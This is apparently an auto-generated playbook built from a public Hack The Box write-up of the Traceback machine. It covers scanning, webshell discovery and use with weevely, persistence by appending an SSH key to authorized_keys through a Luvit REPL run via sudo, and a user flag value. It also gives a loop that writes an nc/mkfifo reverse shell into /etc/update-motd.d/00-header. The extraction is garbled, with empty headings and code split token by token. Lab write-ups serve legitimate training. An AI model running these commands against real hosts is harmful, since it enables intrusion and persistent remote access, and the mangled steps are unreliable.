# Traceback - Write-up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E054F407639B21BF`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Traceback/traceback-HTB-WU-noraj.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Traceback/traceback-HTB-WU-noraj.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for Traceback - Write-up.

## Concept

Public write-up for Traceback - Write-up.

## Objective

Reproduce the documented solution for Traceback - Write-up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- :
- take a webshell focused dictionary for that.
- Upload the agent (a classic HTTP server + wget). Trigger the webshell agent:
- access a proper TTY rather than a webshell.

## Tools

nmap, wget, netcat, python, file

## Phases

### analysis: :

→ ,

```bash
Nmap scan report for {target_ip}
Host is up (0.025s latency).
```

**Expected:** # Nmap 7.80 scan initiated Sun Mar 15 16:33:24 2020 as: nmap -sSCV -p 80,22 -oA nmap_services
{target_ip}
...
PORT
STATE SERVICE VERSION
22/tcp open ssh
OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|
2048 96:25:51:8e:6c:83:07:48:ce:11:4b:1f:e5:6d:8a:28 (RSA)
|
256 54:bd:46:71:14:bd:b2:42:a1:b6:b0:2d:94:14:3b:0d (ECDSA)
|_ 256 4d:c3:f8:52:b8:85:ec:9c:3e:4d:57:2c:4a:82:fd:86 (ED25519)
80/tcp open http?
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
...
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Sun Mar 15 16:35:12 2020 -- 1 IP address (1 host up) scanned in 108.17 seconds

### exploitation: take a webshell focused dictionary for that.

→ ,

**Expected:** $ dirsearch -u http://{target_ip}/ -e php -w
~/CTF/tools/SecLists/Discovery/Web-Content/CommonBackdoors-PHP.fuzz.txt
...
_|. _ _ _ _ _ _|_
v0.3.9
(_||| _) (/_(_|| (_| )
...
Extensions: php | HTTP method: get | Threads: 10 | Wordlist size: 80
...
Error Log: /home/noraj/.dirsearch/logs/errors-20-03-15_16-24-24.log
...
Target: http://{target_ip}/

### exploitation: Upload the agent (a classic HTTP server + wget). Trigger the webshell agent:

→ ,

**Expected:** $ weevely terminal http://{target_ip}/agentnoraj.php noraj
...
[+] weevely 4.0.1
...
[+] Target:
{target_ip}
[+] Session:
/home/noraj/.weevely/sessions/{target_ip}/agentnoraj_0.session
...
[+] Browse the filesystem or execute commands starts the connection
[+] to the target. Type :help for more information.
...
weevely> id
uid=1000(webadmin) gid=1000(webadmin)
groups=1000(webadmin),24(cdrom),30(dip),46(plugdev),111(lpadmin),112(sambashare)

### exploitation: access a proper TTY rather than a webshell.

, → , → , →

```python
Last login: Sun Mar 15 09:14:09 2020 from {target_ip}
webadmin@traceback:~$
```

**Expected:** $ cat ~/.ssh/id_rsa.pub
ssh-rsa
AAAAB3NzaC1yc2EAAAADAQABAAABgQDceD2CV1rqU+7fcduAqZ9bK4jdOQphI7J7AYUAzmHARAp/fNq4XQet3bLg73yugh72MRT6aJUWEM2iP1/gmyRgJUxx65qESG/OAUlzIOBSQUiw2sP+3++/qsBJ76y7/xfnIq/F6YDJSaqpm+eG4G4SrVqNvKNzZTYbAXJ4Fw62bAD04cvMsDeiarkS0mAZkLUzBYI8aDimHt0J2N0OGLC/hLMDZeDzjtixb/4dVNFIoRHyZv3fTNsRLDScKxxHSP+e1CUfAQ6dtlpzqAj1IW7GkaZWxBxRIyVEtFrkYSQzM/ycYtKwhXkySPbtlO1xcjr4/FpOWfYq0LiuF71+Pt/QfwYv1UKIqJ+swZlm/zb/cpu8ESARrs5mb4OTTBwb3TSmOIj5iYaEwhXGueB/Cq7TH6HQjGDZqiOOX6q1ymiGdWfkNCAj4wywaPlIB+d90NH/G0gfuk+2CFcm2us7pIvELqGh5ZqcCGdGQtqlQBsC2HdzSkiQqlGLBIDk3fcJ/ms=
...
noraj@penarch
...
$ ssh webadmin@{target_ip} -i ~/.ssh/id_rsa
The authenticity of host '{target_ip} ({target_ip})' can't be established.
ECDSA key fingerprint is SHA256:7PFVHQKwaybxzyT2EcuSpJvyQcAASWY9E/TlxoqxInU.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '{target_ip}' (ECDSA) to the list of known hosts.
#################################
-------- OWNED BY XH4H ---------
- I guess stuff could have been configured better ˆˆ -
#################################
...
Welcome to Xh4H land
...
Failed to connect to https://changelogs.ubuntu.com/meta-release-lt

### analysis: as sysadmin:

→ ,

**Expected:** webadmin@traceback:~$ sudo -l
Matching Defaults entries for webadmin on traceback:
env_reset, mail_badpass,
secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin
...
User webadmin may run the following commands on traceback:
(sysadmin) NOPASSWD: /home/webadmin/luvit
...
webadmin@traceback:~$ sudo -u sysadmin /home/webadmin/luvit
Welcome to the Luvit repl!
>

### post_exploitation: key to get persistence:

→ , → ,

**Expected:** file =
io.open
(
"/home/sysadmin/.ssh/authorized_keys"
,
"a"
)
local
file:
write
(
"ssh-rsa
AAAAB3NzaC1yc2EAAAADAQABAAABgQDceD2CV1rqU+7fcduAqZ9bK4jdOQphI7J7AYUAzmHARAp/fNq4XQet3bLg73yugh72MRT6aJUWEM2iP1/gmyRgJUxx65qESG/OAUlzIOBSQUiw2sP+3++/qsBJ76y7/xfnIq/F6YDJSaqpm+eG4G4SrVqNvKNzZTYbAXJ4Fw62bAD04cvMsDeiarkS0mAZkLUzBYI8aDimHt0J2N0OGLC/hLMDZeDzjtixb/4dVNFIoRHyZv3fTNsRLDScKxxHSP+e1CUfAQ6dtlpzqAj1IW7GkaZWxBxRIyVEtFrkYSQzM/ycYtKwhXkySPbtlO1xcjr4/FpOWfYq0LiuF71+Pt/QfwYv1UKIqJ+swZlm/zb/cpu8ESARrs5mb4OTTBwb3TSmOIj5iYaEwhXGueB/Cq7TH6HQjGDZqiOOX6q1ymiGdWfkNCAj4wywaPlIB+d90NH/G0gfuk+2CFcm2us7pIvELqGh5ZqcCGdGQtqlQBsC2HdzSkiQqlGLBIDk3fcJ/ms=
...
noraj@penarch"
)
...
file:
close
()

### flag_recovery: Then we can log in as sysadmin over ssh & get the user flag.

→ ,

**Expected:** $ ssh sysadmin@{target_ip} -i ~/.ssh/id_rsa
#################################
-------- OWNED BY XH4H ---------
- I guess stuff could have been configured better ˆˆ -
#################################
...
Welcome to Xh4H land
...
Failed to connect to https://changelogs.ubuntu.com/meta-release-lts. Check your Internet
connection or proxy settings
...
Last login: Sun Mar 15 09:42:11 2020 from {target_ip}
$ cat user.txt
c24349701ae38c33ffbf0cceb2c46020

### analysis: indefinitely.

→ ,

**Expected:** true
while
do
echo
'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {target_ip} 9999 >/tmp/f'
>>
/etc/update-motd.d/00-header
...
done

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Traceback/traceback-HTB-WU-noraj.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Traceback/traceback-HTB-WU-noraj.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
